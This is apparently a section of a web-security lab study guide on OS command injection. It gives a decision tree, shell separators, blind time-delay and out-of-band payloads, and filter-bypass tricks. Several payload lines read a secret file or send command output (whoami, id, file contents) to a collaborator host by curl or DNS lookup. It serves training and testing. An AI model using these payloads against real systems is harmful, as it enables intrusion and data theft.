# OS Command Injection

[← Back to index](../README.md) · Stage 3 (read the file)

When a feature passes your input into a shell command, a separator lets you append your own.

> **The one rule:** **Find** the sink → inject a **separator** + command → **confirm** execution (output, delay, or OAST) → **read** the file in-band or out-of-band. Confirm before assuming failure.

## Decision tree

```mermaid
flowchart TD
  A["Feature runs a system task?"] --> B["Inject separator + command"]
  B --> C{"See command output?"}
  C -->|yes| VIS["In-band: cat the file"]
  C -->|no| D{"Response delayed by sleep?"}
  D -->|yes| TIME["Blind: time-based / redirect output"]
  D -->|no| OAST["Blind: exfil via Collaborator"]
  VIS --> OUT["Read /home/carlos/secret"]
  TIME --> OUT
  OAST --> OUT
```

## 1. Find the sink

Features that obviously shell out: DNS/ping lookups, image/PDF conversion, file compression, stock checks, feedback mailers, backups.

## 2. Separators & placement

```bash
; cmd      | cmd      & cmd      && cmd      || cmd      %0a cmd
# inside quotes / arguments — command substitution:
$(cmd)     `cmd`     "; cmd; "     ' ; cmd ; '
```

## 3. Blind confirmation

```bash
& ping -c 10 127.0.0.1 &            # time delay
& nslookup `whoami`.ID.COLLAB &     # OAST, carries data in the subdomain
& curl https://ID.COLLAB/?x=$(id|base64) &
```

## 4. Read the file

```bash
| cat /home/carlos/secret                               # in-band
& cat /home/carlos/secret > /var/www/images/s.txt &     # blind -> GET it
& nslookup `cat /home/carlos/secret`.ID.COLLAB &        # blind -> OAST
```

## Troubleshooting

- **No output, assumed failed** → test a timing payload; it may be blind.
- **Separator filtered** → rotate `; | & %0a $() \`\``.
- **Inside quotes** → break out first, or use `$()` mid-string.
- **Spaces filtered** → `${IFS}` or `<` redirection.
- **OAST subdomain has bad chars** → base64 the data first.
